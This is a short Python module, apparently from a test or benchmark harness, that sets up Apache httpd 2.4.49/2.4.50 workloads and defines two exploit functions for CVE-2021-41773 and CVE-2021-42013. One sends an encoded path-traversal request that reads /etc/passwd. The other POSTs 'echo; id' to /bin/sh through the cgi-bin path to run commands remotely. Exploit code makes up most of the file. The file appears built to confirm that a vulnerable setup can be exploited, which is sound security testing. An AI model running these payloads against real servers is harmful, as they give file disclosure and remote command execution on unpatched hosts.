"""Apache httpd 2.4.49/2.4.50 with the CVE-2021-41773/42013 configuration; static serving only."""

import http.client

from workloads.apache import HOST, keepalive, range_request, ready, train  # noqa: F401

TESTS = [range_request, keepalive]
# 2.4.49 decodes ".%2e" after its traversal check; 2.4.50 fixed that but not "%%32%65" (CVE-2021-42013).
DOTS = (".%2e", ".%%32%65")


def send(port, method, path, body=None):
    client = http.client.HTTPConnection(HOST, port, timeout=10)
    try:
        client.request(method, path, body=body)
        response = client.getresponse()
        return response.status, response.read()
    finally:
        client.close()


def path_traversal_read(port):
    """CVE-2021-41773/42013: read /etc/passwd outside DocumentRoot."""
    for dots in DOTS:
        status, body = send(port, "GET", "/icons/" + f"{dots}/" * 4 + "etc/passwd")
        if b"root:x:0:0" in body:
            return True, f"HTTP {status}, read /etc/passwd ({dots})"
    return False, f"HTTP {status}: {body[:80]!r}"


def cgi_rce(port):
    """CVE-2021-41773/42013 with mod_cgid: run /bin/sh as a CGI script."""
    for dots in DOTS:
        status, body = send(port, "POST", "/cgi-bin/" + f"{dots}/" * 4 + "bin/sh", b"echo; id")
        if b"uid=" in body:
            return True, f"HTTP {status}: {body.strip()[:60].decode(errors='replace')} ({dots})"
    return False, f"HTTP {status}: {body[:80]!r}"


EXPLOITS = [path_traversal_read, cgi_rce]
